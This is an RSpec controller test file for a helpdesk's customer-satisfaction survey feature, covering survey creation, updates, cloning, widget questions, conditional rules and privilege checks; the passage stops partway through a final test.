# frozen_string_literal: true
# rubocop:disable Cop/CopDisableFinder, Rails/HttpPositionalArguments
require 'spec_helper'
RSpec.describe SurveysController, type: :controller, v2_controller: true do
  include SurveysTestHelper
  include Ticket::TicketsTestHelper
  before do
    setup
  end
  before_all do
    @survey = create_survey
  end
  def setup_v4
    stub_private_api
    @survey_v4 = create_v4_survey
  end
  def setup_v4_esm(workspace_id)
    stub_private_api
    @survey_v4 = create_v4_survey(workspace_id)
  end
  def setup_raw_survey
    stub_private_api
    @survey_v4 = create_raw_v4_survey
  end
  def setup_v4_widget(workspace_id)
    stub_private_api
    @survey_v4 = create_v4_survey_widget(workspace_id)
  end
  def setup_v4_widget_rating(workspace_id)
    stub_private_api
    @survey_v4 = create_v4_survey_rating_widget(workspace_id)
  end
  def teardown_v4
  end
  def wrap_cname(params)
    { :survey => params }
  end
  it "index page" do
    get(:index, controller_params)
    assert_response(200)
    assert_includes(response.body, "id")
  end
  it "create" do
    stub_private_api
    params = survey_create_params(Faker::Name.name)
    post(:create, construct_params({}, params))
    result = parse_response(@response.body)
    assert_response(201)
    expect(Survey.last.name).to(eq(params[:name]))
  end
  it "active scoper" do
    params = survey_params(Faker::Name.name, "Good to Bad", "Ticket Closure")
    post(:create, construct_params({ :active => "1" }, params))
    parse_response(@response.body)
  end
  it "csat v4 enabled scoper" do
    begin
      setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_response(200)
    ensure
      (
      teardown_v4)
    end
  end
  it "with esm load objects" do
    begin
      (
      allow_any_instance_of(Account).to(receive(:has_admin_tasks).and_return(true))
      allow_any_instance_of(SurveysController).to(receive(:allowed_to_access?).and_return(true))
      allow_any_instance_of(SurveysController).to(receive(:accessible_workspace).and_return(true))
      allow_any_instance_of(SurveysController).to(receive(:check_user_workspace).and_return(true))
      get(:index, controller_params)
      assert_response(200))
    ensure

    end
  end

  it "create with nthconfig" do
    setup_v4
    params = survey_update_params.merge!({ regulate_count: 5, regulate_expiry: 10 })
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_response(200)
  end

  it "create with questions" do
    setup_v4
    params = survey_update_params.merge!({ survey_questions: Array.wrap(survey_question_params) })
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_response(200)
  end

  it "create with no option" do
    setup_v4
    params = survey_update_params.merge!({ survey_questions: Array.wrap(survey_question_params) })
    params[:survey_questions][0][:survey_question_choices][0].delete(:option)
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_includes(response.body, "Survey Choice cannot be empty")
    assert_response(400)
  end

  it "update" do
    setup_v4
    params = survey_update_params
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_response(200)
    expect(Survey.last.name).to(eq(params[:name]))
    expect(SurveyConstants::SURVEY_SEND_WHILE.key(Survey.last.send_while)).to(eq(params[:survey_trigger_event]))
  end

  it "show" do
    setup_v4
    get(:show, controller_params(id: @survey_v4.id))
    assert_response(200)
  end

  it "duplicate survey title" do
    setup_v4
    params = survey_create_params(@survey_v4.name)
    post(:create, construct_params({}, params))
    assert_response(409)
    assert_includes(response.body, 'It should be a unique value')
  end

  it "invalid survey trigger event" do
    setup_v4
    params = survey_update_params.merge({ survey_trigger_event: 'ticket close' })
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_response(400)
    assert_includes(response.body, "It should be one of these values: 'Ticket Closure,Ticket Resolution,All Replies,Agent Specified Emails")
  end

  it "preview" do
    setup_v4
    Sidekiq::Worker.clear_all
    Sidekiq::Testing.fake! do
      put(:preview, construct_params({ id: @survey_v4.id }, {name: @survey_v4.name}))
      job = Sidekiq::Queues.jobs_by_queue["deliver_emails_trial"]
      expect(1).to(eq(job.size))
      assert_response(200)
    end
  end

  it "activate survey" do
    setup_v4
    put(:activate, construct_params({ id: @survey_v4.id }, active: true))
    assert_response(200)
  end

  it "deactivate survey" do
    setup_v4
    put(:deactivate, construct_params({ id: @survey_v4.id }, active: false))
    assert_response(200)
  end

  it "save activate survey" do
    setup_v4
    params = survey_update_params.merge({ active: true })
    put(:update, construct_params({ id: @survey_v4.id }, params))
    assert_response(200)
    expect(Survey.last.name).to(eq(params[:name]))
    expect(SurveyConstants::SURVEY_SEND_WHILE.key(Survey.last.send_while)).to(eq(params[:survey_trigger_event]))
  end

  it "notification response" do
    get(:notification, controller_params(:send_while => "Ticket Resolution"))
    assert_response(200)
    expect((JSON.parse(response.body)["notification"]["ticket_resolved"] == @account.email_notifications.find_by(:notification_type => ([Itil::EmailNotification::TICKET_CLOSED, Itil::EmailNotification::TICKET_RESOLVED])).requester_notification)).to be_truthy
  end

  it "survey count" do
    setup_v4
    get(:response_count, controller_params(id: @survey_v4.id))
    assert_response(200)
    assert_includes(response.body, "count")
  end

  it "delete inactive survey" do
    setup_v4
    survey_count = @account.surveys.count
    @survey_result = create_survey_result(@survey_v4.id)
    result_count = @account.survey_results.count
    @survey_remark = create_survey_remark(@survey_result.id)
    remark_count = @account.survey_remarks.count
    delete(:destroy, controller_params(id: @survey_v4.id))
    assert_response(204)
    expect((@account.survey_remarks.count == (remark_count - 1))).to be_truthy
    expect((@account.survey_results.count == (result_count - 1))).to be_truthy
    expect((@account.surveys.count == (survey_count - 1))).to be_truthy
  end

  it "create v4" do
    begin
      (setup_v4
      params = { :name => Faker::Name.name }
      post(:create, construct_params({}, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name])))
    ensure
      teardown_v4
    end
  end
  it "update v4" do
    begin
      (setup_v4
      params = survey_params_v4(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_response(200))
    ensure
      teardown_v4
    end
  end
  it "update v4 with link text" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:csat_link_text] = "fill the survey"
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      @survey_v4.reload
      assert_response(200)
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("fill the survey")).to(eq(true)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with widget question" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id)))
    ensure
      teardown_v4
    end
  end
  it "update v4 with widget question wo emo" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      choices = widget_question.survey_question_choices.map(&:option)
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect((not content.include?("https://assets.freshservice.com/csat_small/"))).to be_truthy
      expect(content.include?("question_id=#{widget_question.id}")).to(eq(true))
      expect(2).to(eq(content.scan(/question_id=#{widget_question.id}/).count))
      choices.each { |choice| expect(content.include?(choice)).to(eq(true)) })
    ensure

      teardown_v4
    end
  end
  it "update v4 with widget question choice emo" do
    begin
      (setup_v4_widget({workspace_id: Workspace::PRIMARY_WORKSPACE_DISPLAY_ID})
      params = survey_params_v4_with_questions_widget(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions_widget(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("question_id=#{widget_question.id}")).to(eq(true))
      expect(content.include?("https://assets.freshservice.com/csat_small/101.png")).to(eq(true))
      expect(2).to(eq(content.scan(/question_id=#{widget_question.id}/).count)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with widget question rating" do
    begin
      (setup_v4_widget_rating({workspace_id: Workspace::PRIMARY_WORKSPACE_DISPLAY_ID})
      params = survey_params_v4_with_rating_widget(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_rating_widget(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("question_id=#{widget_question.id}")).to(eq(true))
      expect(content.include?("https://assets.freshservice.com/csat_small/star-widget.png")).to(eq(true))
      expect(2).to(eq(content.scan(/question_id=#{widget_question.id}/).count)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with text widget question" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      allow_any_instance_of(SurveyQuestion).to(receive(:question_type).and_return(3))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("Take the survey")).to(eq(true))
      expect(content.include?("/fill_survey")).to(eq(true)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with widget question invalid question id" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      assert_response(200)
      expect(@survey_v4.config.dig(:csat_link_question)).to(eq(widget_question.id))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      allow_any_instance_of(Survey).to(receive(:config).and_return(:csat_link_question => -1))
      content = ticket_drop.satisfaction_survey
      expect(content.include?("Take the survey")).to(eq(true)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with no widget question" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      allow_any_instance_of(Survey).to(receive(:config).and_return({}))
      content = ticket_drop.satisfaction_survey
      expect(content.include?("Take the survey")).to(eq(true)))
    ensure

      teardown_v4
    end
  end
  it "update v4 with widget qn error" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      q_params = survey_params_v4_with_questions(@survey_v4)
      q_params.delete(:csat_link_text)
      q_params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, q_params))
      @survey_v4.reload
      ticket = create_ticket
      expect_any_instance_of(SurveyQuestion).to receive(:survey_question_choices).and_raise(StandardError)
      allow(Survey).to(receive(:matching_survey).and_return(@survey_v4))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("Take the survey")).to(eq(true)))
    ensure

      teardown_v4
    end
  end
  it "check support v4 blue print" do
    setup_v4
    params = survey_params_v4_with_questions(@survey_v4)
    put(:update, construct_params({ :id => @survey_v4.id }, params))
    widget_question = @survey_v4.widget_questions.first
    q_params = survey_params_v4_with_questions(@survey_v4)
    q_params.delete(:csat_link_text)
    q_params[:csat_link_question] = widget_question.id.to_s
    put(:update, construct_params({ :id => @survey_v4.id }, q_params))
    @survey_v4.reload
    survey_json = SurveyBlueprint.render_as_json(@survey_v4, :view => :private_v4_show_support_view)
    expect("csat_link_question").to(eq(survey_json["widget_type"]))
    expect(@survey_v4.name).to(eq(survey_json["name"]))
    expect(@survey_v4.config.dig("csat_link_question")).to(eq(survey_json["csat_link_question"]))
  end
  it "check support v4 clone with widget qn" do
    begin
      @survey_v4 = setup_raw_survey
      @survey_v4.update(workspace_id: Workspace.primary_workspace_display_id)
      params = survey_params_v4_with_rating_widget(@survey_v4)
      options = %w['option 1' 'option 2']
      params[:survey_questions].each do |survey_question|
        survey_question[:survey_question_choices].zip(options).each do |choice, option|
          choice[:option] = option
        end
      end
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      widget_question = @survey_v4.widget_questions.first
      params.delete(:csat_link_text)
      params[:csat_link_question] = widget_question.id.to_s
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      @survey_v4.reload
      params[:name] = "Clone Of #{params[:name]}"
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      cloned_survey = Account.current.surveys.where(:name => params[:name]).first
      clone_widget_qn = cloned_survey.config.dig(:csat_link_question)
      clone_qn = cloned_survey.survey_questions.find_by(:id => clone_widget_qn)
      expect(widget_question.question).to(eq(clone_qn.question))
      ticket = create_ticket
      allow(Survey).to(receive(:matching_survey).and_return(cloned_survey))
      ticket_drop = ticket.to_liquid
      content = ticket_drop.satisfaction_survey
      expect(content.include?("https://assets.freshservice.com/csat_small/")).to(eq(true))
      expect(content.include?("question_id=#{clone_qn.id}")).to(eq(true))
      expect(2).to(eq(content.scan(/question_id=#{clone_qn.id}/).count))
    ensure

      teardown_v4
    end
  end
  it "show v4" do
    setup_v4
    get(:show, controller_params(:id => @survey_v4.id))
    assert_response(200)
  end
  it "clone v4" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:name] = ("Copy of" + params[:name])
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name])))
    ensure
      teardown_v4
    end
  end
  it "clone with errors" do
    begin
      (setup_v4
      params = survey_params_v4(@survey_v4)
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      result = parse_response(@response.body)
      expect("Validation failed").to(eq(result["description"]))
      expect("duplicate_value").to(eq(result["errors"][0]["code"]))
      assert_response(409))
    ensure
      teardown_v4
    end
  end
  it "reorder" do
    params = { :reorderlist => ({ rand((1..3)).to_s => rand((7..9)), rand((4..6)).to_s => (1..3), rand((7..9)).to_s => rand((4..6)) }) }
    put(:reorder, construct_params(params))
    assert_response(200)
  end
  it "update state" do
    begin
      setup_v4
      allow_any_instance_of(SurveyV4Validation).to receive(:valid?).and_return(true)
      params = { :state => false }
      post(:update_state, construct_params({ :id => @survey_v4.id }, :state => false))
      assert_response(200)
    ensure
      teardown_v4
    end
  end
  it "can activate deactivate positive" do
    begin
      (
      primary_workspace = @account.workspaces.find_by(:primary => true)
      primary_workspace.make_current
      setup_v4_esm(:workspace_id => (primary_workspace&.display_id))
      post(:update_state, construct_params(:id => @survey_v4.id, :survey => ({ :id => @survey_v4.id, :workspace_id => (primary_workspace&.display_id) })))
      assert_response(200))
    ensure
      (teardown_v4
      )
    end
  end
  it "can activate deactivate negative" do
    begin
      (
      primary_workspace = @account.workspaces.find_by(:primary => true)
      primary_workspace.make_current
      setup_v4_esm(:workspace_id => (primary_workspace&.display_id))
      post(:update_state, construct_params(:id => @survey_v4.id, :survey => ({ :id => @survey_v4.id })))
      assert_response(400))
    ensure
      (teardown_v4
      )
    end
  end

  it "show checkbox" do
    ticket = create_ticket
    get(:show_survey_checkbox, construct_params(ticket_id: ticket.display_id))
    assert_response(200)
  end

  it "preview v4" do
    begin
      (setup_v4
      Sidekiq::Worker.clear_all
      Sidekiq::Testing.fake! do
        put(:preview, construct_params({ :id => @survey_v4.id }, survey_params_v4(@survey_v4)))
        job = Sidekiq::Queues.jobs_by_queue["deliver_emails_trial"]
        expect(1).to(eq(job.size))
        assert_response(200)
      end)
    ensure
      teardown_v4
    end
  end
  it "preview v4 with errors" do
    begin
      (setup_v4
      allow_any_instance_of(Survey).to(receive(:valid_survey?).and_return(false))
      put(:preview, construct_params({ :id => @survey_v4.id }, survey_params_v4(@survey_v4)))
      result = parse_response(@response.body)
      expect("Validation failed").to(eq(result["description"]))
      assert_response(400))
    ensure

      teardown_v4
    end
  end
  it "update state invalid survey" do
    begin
      setup_v4
      allow_any_instance_of(SurveyV4Validation).to receive(:valid?).and_return(true)
      @survey_v4.survey_questions = []
      params = { :state => true }
      post(:update_state, construct_params(:id => @survey_v4.id, :state => true))
      result = parse_response(@response.body)
      expect("Validation failed").to(eq(result["description"]))
      expect("Survey is incomplete. Please complete before activating").to(eq(result["errors"][0]["message"]))
      assert_response(400)
    ensure
      teardown_v4
    end
  end
  it "update state with errors" do
    begin
      setup_v4
      allow_any_instance_of(described_class).to(receive(:save).and_return(false))
      post(:update_state, construct_params(:id => @survey_v4.id, :state => false))
      assert_response(400)
    ensure

      teardown_v4
    end
  end
  it "survey questions invalid count v4" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:survey_questions] = Array.new(31) { survey_question_params_v4 }
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_includes(response.body, "Number of Questions should be less than '30'")
      assert_response(400))
    ensure
      teardown_v4
    end
  end
  it "survey question choices invalid count v4" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:survey_questions][0][:survey_question_choices] = Array.new(6) { survey_question_choice_params_v4 }
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_includes(response.body, "Number of Choices should be between '2' and '5'")
      assert_response(400))
    ensure
      teardown_v4
    end
  end
  it "get filter component data" do
    params = { :modules => (["ticket"]) }
    get(:filter_component_source_data, construct_params(params))
    assert_response(200)
  end

  it 'gets filter component data if the user has view_triggers privilege' do
    custom_role = create_role(name: 'restricted create, edit and delete triggers', privilege_list: @account.users.first.abilities - %i[create_triggers edit_triggers delete_triggers])
    restricted_user = add_agent(@account, role_ids: [custom_role.id.to_s], privileges: custom_role.privileges)
    @request.env['HTTP_AUTHORIZATION'] = ActionController::HttpAuthentication::Basic.encode_credentials(restricted_user.single_access_token, 'X')
    get(:filter_component_source_data, **construct_params(modules: ['ticket']))
    expect(response).to have_http_status(:ok)
  end

  it 'does not get filter component data if the user lacks view_triggers privilege' do
    restricted_user = create_dummy_customer
    @request.env['HTTP_AUTHORIZATION'] = ActionController::HttpAuthentication::Basic.encode_credentials(restricted_user.single_access_token, 'X')
    get(:filter_component_source_data, **construct_params(modules: ['ticket']))
    expect(response).to have_http_status(:forbidden)
  end

  it "esm get filter component data" do
    allow(controller).to receive(:check_user_workspace).and_return(true)
    global_workspace = Account.current.workspaces.find_by(display_id: (Workspace::GLOBAL_WORKSPACE_DISPLAY_ID))
    global_workspace.make_current
    allow_any_instance_of(SurveysController).to(receive(:private_api?).and_return(true))
    allow_any_instance_of(User).to(receive(:privileged_workspaces_cache).and_return([global_workspace.display_id]))
    params = { modules: (['ticket']), workspace_id: global_workspace.display_id }
    get :filter_component_source_data, construct_params(params)
    assert_response(200)
    primary_workspace = Account.current.workspaces.find_by(primary: true).make_current
    allow_any_instance_of(User).to(receive(:privileged_workspaces_cache).and_return([primary_workspace.display_id]))
    allow_any_instance_of(SurveysController).to(receive(:fetch_current_workspace).and_return(primary_workspace))
    params = { modules: (['ticket']), workspace_id: primary_workspace.display_id }
    get :filter_component_source_data, construct_params(params)
    assert_response(200)
  end
  it "update name" do
    setup_v4
    post(:update_name, construct_params(:id => @survey_v4.id, :name => Faker::Name.name))
    assert_response(200)
  end
  it "update name failure" do
    begin
      setup_v4
      allow_any_instance_of(described_class).to receive(:save).and_return(false)
      post(:update_name, construct_params(id: @survey_v4.id, name: nil))
      assert_response(400)
    ensure

      teardown_v4
    end
  end
  it "survey question validation error" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:survey_questions][0][:survey_question_choices][0][:option] = Faker::Lorem.paragraph(sentence_count: 200)
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_response(400))
    ensure
      teardown_v4
    end
  end
  it "update v4 with rules" do
    begin
      (setup_v4
      params = survey_params_v4_with_questions(@survey_v4)
      params[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => "is", "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => "hide", "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      put(:update, construct_params({ :id => @survey_v4.id }, params))
      assert_response(200))
    ensure
      teardown_v4
    end
  end
  it "clone v4 with rules" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      params = survey_params_v4_with_questions_for_v4_clone(@survey_v4)
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => "is", "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => "hide", "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      params[:name] = ("Copy of" + params[:name])
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name]))
      rule_data = Survey.last.config[:rule_data]
      survey_questions = Survey.last.survey_questions
      expect(survey_questions[0].id.to_s).to(eq(rule_data[0]["condition"][0]["name"]))
      expect(survey_questions[0]&.survey_question_choices[0].id.to_s).to(eq(rule_data[0]["condition"][0]["value"]))
      expect(survey_questions[1].id.to_s).to(eq(rule_data[0]["action"][0]["value"])))
    ensure
      teardown_v4
    end
  end
  it "clone migrated survey" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.config[:primary_question_id] = @survey_v4.survey_questions[0].id
      @survey_v4.config[:followup_map] = { 301 => (@survey_v4.survey_questions[0]&.id), 201 => (@survey_v4.survey_questions[1]&.id) }.to_json
      @survey_v4.save
      params = survey_params_v4_with_questions_for_v4_clone(@survey_v4)
      params[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => "is", "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => "hide", "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      params[:primary_question_id] = @survey_v4.survey_questions[0].id
      params[:followup_map] = { 301 => (@survey_v4.survey_questions[0]&.id), 201 => (@survey_v4.survey_questions[1]&.id) }.to_json
      params[:name] = ("Copy of" + params[:name])
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name]))
      rule_data = Survey.last.config[:rule_data]
      survey_questions = Survey.last.survey_questions
      expect(survey_questions[0].id.to_s).to(eq(rule_data[0]["condition"][0]["name"]))
      expect(survey_questions[0]&.survey_question_choices[0].id.to_s).to(eq(rule_data[0]["condition"][0]["value"]))
      expect(survey_questions[1].id.to_s).to(eq(rule_data[0]["action"][0]["value"]))
      expect(survey_questions[0].id).to(eq(Survey.last.config[:primary_question_id]))
      expect(survey_questions[0].id).to(eq(Survey.last.config[:followup_map][301]))
      expect(survey_questions[1].id).to(eq(Survey.last.config[:followup_map][201])))
    ensure
      teardown_v4
    end
  end
  it "clone v4 with rules with is empty" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 5 }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      params = survey_params_v4_with_questions_for_v4_clone(@survey_v4)
      params[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => "is_empty" }]), "action" => ([{ "name" => "hide", "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      params[:name] = ("Copy of" + params[:name])
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name]))
      rule_data = Survey.last.config[:rule_data]
      survey_questions = Survey.last.survey_questions
      expect(survey_questions[0].id.to_s).to(eq(rule_data[0]["condition"][0]["name"]))
      expect(nil).to(eq(rule_data[0]["condition"][0]["value"]))
      expect(survey_questions[1].id.to_s).to(eq(rule_data[0]["action"][0]["value"])))
    ensure
      teardown_v4
    end
  end
  it "clone v4 with rules with includes" do
    begin
      (setup_v4
      @survey_v4.survey_questions[1].position = 2
      @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 3, "value" => ([@survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s, @survey_v4.survey_questions[0]&.survey_question_choices[1]&.id.to_s]) }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      @survey_v4.save
      params = survey_params_v4_with_questions_for_v4_clone(@survey_v4)
      params[:name] = ("Copy of" + params[:name])
      params[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => "includes", "value" => ([@survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s, @survey_v4.survey_questions[0]&.survey_question_choices[1]&.id.to_s]) }]), "action" => ([{ "name" => "hide", "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
      post(:clone, construct_params({ :id => @survey_v4.id }, params))
      assert_response(201)
      expect(Survey.last.name).to(eq(params[:name]))
      rule_data = Survey.last.config[:rule_data]
      survey_questions = Survey.last.survey_questions
      expect(survey_questions[0].id.to_s).to(eq(rule_data[0]["condition"][0]["name"]))
      assert_includes(rule_data[0]["condition"][0]["value"], survey_questions[0]&.survey_question_choices[0].id.to_s)
      expect(survey_questions[1].id.to_s).to(eq(rule_data[0]["action"][0]["value"])))
    ensure
      teardown_v4
    end
  end
  it "survey emoji conversion" do
    setup_v4
    p_q = @survey_v4.survey_questions[0].id
    @survey_v4.survey_questions[1].position = 2
    @survey_v4.config[:rule_data] = [{ "condition" => ([{ "name" => @survey_v4.survey_questions[0]&.id.to_s, "operator" => 1, "value" => @survey_v4.survey_questions[0]&.survey_question_choices[0]&.id.to_s }]), "action" => ([{ "name" => 1, "value" => @survey_v4.survey_questions[1]&.id.to_s }]) }]
    @survey_v4.config[:primary_question_id] = @survey_v4.survey_questions[0].id
    @survey_v4.config[:followup_map] = { 301 => (@survey_v4.survey_questions[0]&.id), 201 => (@survey_v4.survey_questions[1]&.id) }.to_json
    @survey_v4.save
    result_value = SurveyHelper.transformed_emoticon(@survey_v4, p_q, 2, 301)
    expect(302).to(eq(result_value))
    result_value = SurveyHelper.transformed_emoticon(@survey_v4, p_q, 3, 301)
    expect(302).to(eq(result_value))
    result_value = SurveyHelper.transformed_emoticon(@survey_v4, p_q, 4, 301)
    expect(301).to(eq(result_value))
    result_value = SurveyHelper.transformed_emoticon(@survey_v4, p_q, 5, 301)
    expect(301).to(eq(result_value))
  end
  it "survey title" do
    survey = Survey.new
    t = survey.title("happy")
    expect("awesome").to(eq(t))
    t = survey.title("unhappy")
    expect("not good").to(eq(t))
    t = survey.title("neutral")
    expect("just okay").to(eq(t))
  end
  it "matching survey" do
    begin
      (
      @account.surveys.destroy_all
      survey1 = create_v4_survey(:send_while => (Survey::RESOLVED_NOTIFICATION), :condition_data => ({ "all" => ([{ "name" => "priority", "operator" => "is", "value" => 3, "evaluate_on" => "ticket" }]) }))
